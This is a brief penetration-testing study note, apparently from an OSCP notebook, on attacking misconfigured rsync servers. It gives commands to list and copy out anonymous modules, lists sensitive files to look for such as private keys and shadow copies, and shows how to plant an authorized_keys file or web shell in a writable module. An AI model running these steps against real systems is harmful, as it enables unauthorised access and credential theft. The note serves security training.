# Rsync Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Anonymous module read | module without `auth users` | read every file |
| 2 | Sensitive data in modules | readable module | creds, keys, configs |
| 3 | Writable module → SSH key or cron | `read only = no` | login / code execution |

## 1. Anonymous module read

```shell
rsync rsync://<ip>/                       # list modules
rsync -av --list-only rsync://<ip>/<module>
rsync -av rsync://<ip>/<module> ./<local-dir>
```

## 2. Sensitive data in modules

Common finds: `id_rsa`, `.bash_history`, `wp-config.php`, database dumps, backup archives, `shadow` copies.

## 3. Writable module → SSH key or cron

If the module maps to a home directory or a web root, write `authorized_keys` or a web shell.

```shell
rsync -av ./authorized_keys rsync://<ip>/<module>/.ssh/authorized_keys
```

> Check `read only` in `rsyncd.conf` after a foothold.

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/873 Rsync/Rsync|Rsync]] — main note
- [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index|Index]]
